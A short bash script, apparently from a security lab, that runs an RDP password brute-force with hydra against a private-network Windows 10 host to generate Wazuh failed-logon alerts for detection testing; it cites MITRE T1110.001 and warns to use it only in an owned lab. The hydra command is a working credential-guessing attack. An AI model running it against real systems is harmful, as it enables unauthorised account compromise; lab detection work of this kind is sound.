#!/bin/bash
# ============================================================
# Attack 3 — RDP Brute Force
# MITRE ATT&CK: T1110.001 (Brute Force: Password Guessing)
# Target: Windows 10 victim (192.168.100.81)
# Expected Wazuh alerts: Event 4625 (failed logon) flood
#                        with attacker IP attribution
# ============================================================
# WARNING: Run ONLY in an isolated lab environment you own.
# Prerequisite: RDP must be enabled on the victim machine.
# Prerequisite: Create /tmp/rdp-wordlist.txt with test passwords.
# ============================================================

hydra -l <winuser> -P /tmp/rdp-wordlist.txt -t 2 -w 3 rdp://192.168.100.81
